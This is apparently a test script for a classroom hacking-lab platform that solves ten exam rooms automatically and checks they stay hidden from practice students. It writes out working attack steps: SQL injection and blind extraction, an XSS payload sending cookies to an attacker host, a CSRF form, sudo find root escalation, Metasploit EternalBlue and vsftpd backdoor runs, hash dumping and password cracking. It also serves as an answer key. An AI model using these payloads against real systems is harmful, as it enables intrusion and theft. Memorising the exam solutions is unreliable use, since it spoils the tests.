"""Plays every test room using only what a student can see, and checks that practice classes never show them.

Run:  python tests/test_exams.py http://127.0.0.1:1337 CLASS_CODE FACULTY_PASSWORD
"""
import re
import uuid
from urllib.parse import quote as q

import httpx

from test_rooms import BASE, CODE, FPW, S, flag, has

F = httpx.Client(base_url=BASE, trust_env=False)
assert F.post("/api/faculty/login", json={"password": FPW}).status_code == 200
ROOMS = F.get("/api/faculty/overview").json()["all_rooms"]
XIDS = [r["id"] for r in ROOMS if r["exam"]]
XCODE = "t-exam-" + uuid.uuid4().hex[:6]
K = F.post("/api/faculty/classes", json={"code": XCODE, "name": "exam test", "rooms": XIDS, "active": True}).json()
WL = "--wordlist=/usr/share/wordlists/rockyou.txt"


def new(rid):
    s = S(code=XCODE); s.enter(rid); return s


def find(p, t): return re.search(p, t, re.M).group(1)


def crack(s, t, name, h):
    s.run(t, f"echo '{name}:{h}' > /tmp/h"); return find(r"^(\S+)\s+\(" + name, s.run(t, f"john --format=raw-md5 {WL} /tmp/h"))


def tender():
    s = new("x-sealed-tender"); t = s.term(); s.run(t, "cd tender")
    s.ans("notice", s.run(t, "sha256sum notice.txt").split()[0])
    good = s.run(t, "cat SHA256SUMS")
    bad = [f for h, f in (l.split() for l in s.run(t, "sha256sum bid-*.txt").splitlines()) if h not in good]; assert len(bad) == 1
    s.ans("altered", bad[0]); s.ans("algo", "MD5")
    w = find(r"^(\S+)\s+\(clerk", s.run(t, f"john --format=raw-md5 {WL} clerk.hash")); s.ans("word", w)
    s.ans("offer", flag(s.run(t, f"openssl enc -aes-256-cbc -d -in offer.enc -k {w}")))
    s.ans("reply", ok=False); s.run(t, "openssl enc -aes-256-cbc -in reply.txt -out reply.enc -k wrong"); s.ans("reply", ok=False)
    s.run(t, "openssl enc -aes-256-cbc -salt -pbkdf2 -in reply.txt -out reply.enc -k harbour2026"); s.ans("reply")
    ok = [k for k in "123" if "Verified OK" in s.run(t, f"openssl dgst -sha256 -verify board-pub.pem -signature award.sig award-{k}.txt")]; assert len(ok) == 1
    s.ans("genuine", f"award-{ok[0]}.txt"); s.ans("key", "private"); return s


def ward():
    s = new("x-ward-records"); a, b, c = s.term(0), s.term(1), s.term(2); W = "/srv/ward/"
    s.ans("octal", s.run(a, f"stat -c %a {W}roster.txt").strip()); s.ans("open", flag(s.run(b, "cat /home/meera/notes.txt")))
    for x in ("notes", "charts", "medicines", "counselling", "scans"): s.ans(x, ok=False)
    s.run(a, "chmod 600 notes.txt"); s.ans("notes"); s.run(a, f"chmod 660 {W}charts.csv"); s.ans("charts")
    s.run(a, f"chmod 644 {W}medicines.csv"); s.ans("medicines", ok=False); s.run(a, f"chmod 640 {W}medicines.csv")
    s.run(a, f"setfacl -m u:tara:r {W}medicines.csv"); s.ans("medicines"); has(s.run(c, f"cat {W}medicines.csv"), "saline")
    s.run(a, f"setfacl -m u:dev:--- {W}counselling.txt"); s.ans("counselling"); has(s.run(b, f"cat {W}counselling.txt"), "denied")
    s.run(a, f"setfacl -d -m u:tara:r {W}scans"); s.run(a, f"setfacl -m u:tara:rx {W}scans"); s.ans("scans", ok=False)
    s.run(a, f"echo x > {W}scans/one.txt"); s.ans("scans"); has(s.run(c, f"cat {W}scans/one.txt"), "x")
    rw, r, n = "read and write", "read", "none"
    s.ans("matrix", {f"{i},{j}": v for i, row in enumerate([[rw, r, n], [r, rw, n], [n, n, rw]]) for j, v in enumerate(row)}); s.ans("model", "RBAC")
    no = int(find(r"bill\?no=(\d+)", s.web("/", "username=ravi&password=ravi123")["html"]))
    h = has(s.web(f"/bill?no={no + 1}")["html"], "Kabir"); s.ans("kabir", find(r"Rs (\d+)", h)); s.ans("first", flag(s.web("/bill?no=7001")["html"])); s.ans("bug", "IDOR"); return s


def fest():
    s = new("x-festpass"); has(s.web("/")["html"], "name=discount"); s.ans("field", "discount")
    has(s.web("/profile")["html"], "/profile/save", "organiser"); s.ans("path", "/profile/save")
    r = lambda p, b: f"POST {p} HTTP/1.1\nHost: x\nContent-Type: application/x-www-form-urlencoded\n\n{b}"
    s.ans("book", r("/book", "event=concert&discount=0&seats=1"), ok=False); s.ans("book", r("/book", "event=concert&discount=90&seats=1"))
    s.ans("tier", r("/profile/save", "tier=member&display=A"), ok=False); s.ans("tier", r("/profile/save", "tier=organiser&display=A"))
    for x, bad, good in (("fixprice", "Check in JavaScript that the discount is 0 before the form is sent", "Work out the discount on the server and ignore any value sent by the browser"),
                         ("fixrole", "Encode the tier with Base64", "Read the tier from the account stored on the server and ignore the one in the request")):
        s.ans(x, bad, ok=False); s.ans(x, good)
    assert "FLAG" not in s.web("/book", "event=concert&discount=90&seats=1")["html"] and "FLAG" not in s.web("/profile/save", "tier=organiser")["html"]
    s.ans("tool", "Repeater"); return s


def prints():
    s = new("x-print-room"); t = s.term(); s.ans("who", s.run(t, "whoami").strip()); s.ans("userflag", flag(s.run(t, "cat ~/user.txt")))
    s.run(t, "find /etc -name hostname -exec /bin/sh \\;"); assert s.run(t, "whoami").strip() == "print-svc"; s.run(t, "exit")  # plain find gives nothing
    has(s.run(t, "sudo -l"), "NOPASSWD: /usr/bin/find"); has(s.run(t, "sudo cat /root/root.txt"), "not allowed"); has(s.run(t, "sudo su"), "not allowed"); s.ans("rule", "/usr/bin/find")
    f = s.run(t, 'find / -name "*.bak" 2>/dev/null').strip(); s.ans("file", f); txt = s.run(t, f"cat {f}")
    u, p = find(r"admin_user = (\S+)", txt), find(r"admin_password = (\S+)", txt); s.ans("admin", u)
    s.run(t, f"su {u}"); s.run(t, p); s.ans("private", flag(s.run(t, f"cat /home/{u}/private.txt"))); s.run(t, "exit")
    s.ans("fixrule", ok=False); s.ans("fixfile", ok=False)
    s.run(t, "sudo find /etc/hostname -exec /bin/bash \\;"); assert s.prompt.endswith("# "), s.prompt
    s.ans("rootflag", flag(s.run(t, "cat /root/root.txt"))); s.run(t, "rm /etc/sudoers.d/printing"); s.ans("fixrule"); s.run(t, f"chmod 600 {f}"); s.ans("fixfile")
    s.run(t, "exit"); has(s.run(t, "sudo -l"), "not in the sudoers"); s.ans("rotate", "Change it"); return s


def vinyl():
    s = new("x-vinyl-vault"); t = s.term()
    look = lambda x: s.web("/?find=" + q(x))["html"]
    on = lambda x: "<b>On the shelf" in s.web("/shelf?no=" + q(x))["html"]
    s.ans("unlisted", find(r"<td>7</td><td>([^<]+)", look("' OR 1=1--"))); s.ans("curator", flag(s.web("/login", f"username={q(chr(99) + 'urator' + chr(39) + '--')}&password=x")["html"]))
    n = next(k for k in range(1, 9) if "error" in look(f"' ORDER BY {k}--")) - 1; s.ans("cols", str(n)); assert "SELECT" not in look("'")
    o = look("' UNION SELECT 1,name,sql,4,5 FROM sqlite_master--"); tb = (set(re.findall(r"CREATE TABLE (\w+)", o)) - {"records", "members"}).pop(); s.ans("table", tb)
    s.ans("memo", flag(look(f"' UNION SELECT ref,memo,1,1,1 FROM {tb}--"))); h = find(r"clerk</td><td>([0-9a-f]{32})", look("' UNION SELECT uid,login,pass_md5,level,1 FROM members--"))
    s.ans("clerk", crack(s, t, "clerk", h))
    s.ans("alarm", "".join(next(d for d in "0123456789" if on(f"1 AND (SELECT substr(value,{k},1) FROM config WHERE name='alarm_code')='{d}'")) for k in range(1, 6)))
    for bad in ("Remove the words OR, UNION and -- from everything the visitor types", "Show a plain error page instead of the database error", "Limit every text box to 40 characters in the page"): s.ans("fix", bad, ok=False)
    s.ans("fix", "Use prepared statements, so the visitor's text is passed to the database separately from the SQL"); assert find(r"(Nothing found)", look("' OR 1=1--")); return s


def voice():
    s = new("x-campusvoice"); ip, att = s.m["ip"], s.m["attack_ip"]
    b = lambda url, body=None: s.post(f"/rooms/{s.rid}/browse", url=url, method="POST" if body else "GET", body=body or "")["html"]
    assert "<script>alert" not in b(f"http://{ip}/find?topic=" + q("<script>alert(1)</script>")); s.ans("removed", "script")
    s.ans("reflected", "<script>alert(1)</script>", ok=False); s.ans("reflected", "<b onclick=alert(1)>x</b>", ok=False); s.ans("reflected", "<img src=x onerror=alert(1)>")
    b(f"http://{ip}/", "name=a&message=" + q(f'<script>new Image().src="http://{att}/log?c="+document.cookie</script>')); assert "FLAG" not in b(f"http://{att}/")
    b(f"http://{ip}/", "name=a&message=" + q(f'<img src=x onerror="new Image().src=\'http://{att}/log?c=\'+document.cookie">')); s.ans("cookie", flag(b(f"http://{att}/")))
    has(b(f"http://{ip}/login", "username=student&password=student123"), "/settings/phone", "name=phone")
    p = f'<form action="http://{ip}/settings/phone" method="POST"><input type="hidden" name="phone" value="1"></form>'
    s.ans("csrf", p, ok=False); s.ans("csrf", p + "<script>document.forms[0].submit()</script>"); s.ans("samesite", "SameSite")
    s.ans("fixxss", "Limit messages to 200 characters", ok=False); s.ans("fixxss", "Turn characters such as < and > into HTML entities whenever visitor text is written into a page")
    assert "<img src=x" not in b(f"http://{ip}/"); s.ans("fixcsrf", "Put a secret, unpredictable token in the form and check it on the server")
    has(b(f"http://{ip}/settings/phone", "phone=5"), "refused"); return s


def kiosk():
    s = new("x-file-kiosk"); ip = s.m["ip"]; t = s.term(); has(s.run(t, f"nmap {ip}"), "-Pn")
    o = s.run(t, f"nmap -Pn -sV {ip}"); p = find(r"^(\d+)/tcp.*HttpFileServer", o); s.ans("port", p); s.ans("version", find(r"HttpFileServer httpd (\S+)", o))
    s.run(t, "msfconsole"); has(s.run(t, "search hfs"), "rejetto_hfs_exec"); s.run(t, "use 0"); s.run(t, f"set RHOSTS {ip}"); s.run(t, "set LHOST tun0")
    has(s.run(t, "run"), "no session"); s.run(t, f"set RPORT {p}"); has(s.run(t, "run"), "opened"); s.ans("module", "exploit/windows/http/rejetto_hfs_exec"); s.ans("option", "rport")
    s.ans("root", flag(s.run(t, "type C:\\Users\\Administrator\\Desktop\\root.txt")))
    f = next(l.strip() for l in s.run(t, "dir /s *.txt").splitlines() if "Receipts" in l); s.ans("receipt", flag(s.run(t, f"type {f}")))
    s.ans("ini", find(r"password=(\S+)", s.run(t, "type C:\\HFS\\hfs.ini"))); s.ans("fix", "Update"); return s


def clinics():
    s = new("x-twin-clinics"); t = s.term(); ips = re.findall(r"^10\S+", s.run(t, "cat scope.txt"), re.M); assert len(ips) == 2 and s.m["ip"] in ips
    o = {i: s.run(t, f"nmap -Pn -sV --script vuln {i}") for i in ips}; w = [i for i in ips if "VULNERABLE" in o[i]]; assert len(w) == 1
    s.ans("weak", find(r"Host: ([\w-]+)", o[w[0]])); s.ans("bulletin", "MS17-010")
    s.run(t, "msfconsole"); s.run(t, "use exploit/windows/smb/ms17_010_eternalblue"); s.run(t, "set LHOST tun0")
    s.run(t, "set RHOSTS " + next(i for i in ips if i not in w)); has(s.run(t, "run"), "no session"); s.run(t, "set RHOSTS " + w[0]); has(s.run(t, "run"), "WIN")
    dump = s.run(t, "hashdump"); s.run(t, "shell"); adm = s.run(t, "net localgroup administrators"); s.run(t, "exit")
    u = [l.split(":")[0] for l in dump.splitlines() if l and not l.startswith(("Admin", "Guest"))]
    rogue = next(x for x in u if x in adm); me = next(x for x in u if x not in adm); s.ans("rogue", rogue); s.ans("person", me)
    t2 = s.term(); line = next(l for l in dump.splitlines() if l.startswith(me)); s.run(t2, f"echo '{line}' > h"); s.ans("word", find(r"^(\S+)\s+\(" + me, s.run(t2, f"john --format=NT {WL} h")))
    fs = re.findall(r"C:\\\S.*?\.txt", s.run(t, "search -f *.txt")); fl = {f: s.run(t, f'cat "{f}"') for f in fs}
    s.ans("trial", flag(next(v for v in fl.values() if "trial" in v))); s.ans("dropped", flag(next(v for v in fl.values() if "intruder" in v))); s.ans("worm", "WannaCry"); return s


def mooring():
    s = new("x-old-mooring"); ip = s.m["ip"]; t = s.term(); o = s.run(t, f"nmap -sV {ip}"); s.ans("count", str(len(re.findall(r"/tcp", o)))); s.ans("weak", find(r"(vsftpd \S+)", o))
    s.run(t, "msfconsole"); s.run(t, "use exploit/multi/samba/usermap_script"); s.run(t, f"set RHOSTS {ip}"); s.run(t, "set LHOST tun0"); has(s.run(t, "run"), "no session")
    has(s.run(t, "search vsftpd"), "vsftpd_234"); s.run(t, "use 0"); s.run(t, f"set RHOSTS {ip}"); s.run(t, "set LHOST tun0"); has(s.run(t, "run"), "opened")
    s.ans("module", "exploit/unix/ftp/vsftpd_234_backdoor"); s.ans("uid", find(r"uid=(\d+)", s.run(t, "id"))); s.ans("root", flag(s.run(t, "cat /root/root.txt")))
    s.ans("draft", flag(s.run(t, "grep -r FLAG /home"))); h = find(r"webadmin:(\w+)", s.run(t, "cat /var/backups/site-users.txt")); s.ans("webadmin", crack(s, s.term(), "webadmin", h))
    s.ans("closed", ok=False); s.run(t, "chmod 600 /var/backups/site-users.txt"); s.ans("closed"); return s


def case():
    s = new("x-second-case"); t = s.term(); s.run(t, "cd evidence"); e = s.run(t, "cat reported.eml")
    s.ans("domain", find(r"Return-Path: <hr@([^>]+)", e)); s.ans("relay", find(r"\((\d+\.\d+\.\d+\.\d+)\)", e)); s.ans("spf", find(r"(\w+)=fail", e))
    kb = dict(l.split(",") for l in s.run(t, "cat known-bad.csv").split()[1:]); hit = [(f, kb[h]) for h, f in (l.split() for l in s.run(t, "sha256sum attachments/*").splitlines()) if h in kb]; assert len(hit) == 1
    s.ans("bad", hit[0][0].split("/")[-1]); s.ans("family", hit[0][1])
    acc = s.run(t, "grep Accepted auth.log"); ip = find(r"from (91\S+)", acc); line = next(l for l in acc.splitlines() if ip in l); s.ans("intruder", ip); s.ans("time", line.split()[2])
    s.ans("tries", s.run(t, f'grep "Failed password" auth.log | grep {ip} | wc -l').strip()); s.ans("added", find(r"new user: name=([\w-]+)", s.run(t, "cat auth.log")))
    s.ans("locked", s.run(t, 'find share -name "*.sealed" | wc -l').strip()); s.ans("victimid", flag(s.run(t, "cat share/hr/HOW_TO_OPEN_FILES.txt")))
    day = int(line.split()[1]); good = [r.split() for r in s.run(t, "cat backups.log").splitlines()[1:]]
    s.ans("restore", [r[2] for r in good if r[3] == "OK" and (int(r[0][-2:]), r[1]) < (day, line.split()[2])][-1]); return s


if __name__ == "__main__":
    # the leak test: a practice student must not see, open or start a test room
    p = S(); me = p.c.get("/api/me").json(); assert not any(r["exam"] for r in me["rooms"]) and len(me["rooms"]) == 10
    for x in XIDS: assert p.c.get("/api/rooms/" + x).status_code == 404 and p.c.post(f"/api/rooms/{x}/start", json={}).status_code == 404
    seeded = [c for c in F.get("/api/faculty/overview").json()["classes"] if c["name"] == "Exam (all test rooms)"]; assert seeded and not seeded[0]["active"] and seeded[0]["room_count"] == 10
    assert p.c.post("/api/switch", json={"code": seeded[0]["code"]}).status_code == 403
    print("practice classes do not show the test rooms, and the ready-made exam class is off")
    played = [f() for f in (tender, ward, fest, prints, vinyl, voice, kiosk, clinics, mooring, case)]; assert {s.rid for s in played} == set(XIDS)
    rows = {r["roll"]: r for r in F.get(f"/api/faculty/board?klass={K['id']}").json()["students"]}
    for s in played:
        r = s.c.get("/api/rooms/" + s.rid).json(); qs = [x for t in r["tasks"] for x in t["questions"]]
        assert len(r["solved"]) == len(qs), (s.rid, {x["id"] for x in qs} - set(r["solved"])); assert r["points"] == 100, (s.rid, r["points"]); assert not any(x["hint"] for x in qs)
        assert rows[s.roll]["rooms"][s.rid]["done"]; print(f"{s.rid}: all {len(qs)} questions solved, 100 points")
    for a in [p.roll] + [s.roll for s in played]:
        for x in F.get("/api/faculty/accounts", params={"query": a}).json()["accounts"]: F.delete(f"/api/faculty/accounts/{x['id']}")
    F.delete(f"/api/faculty/classes/{K['id']}")
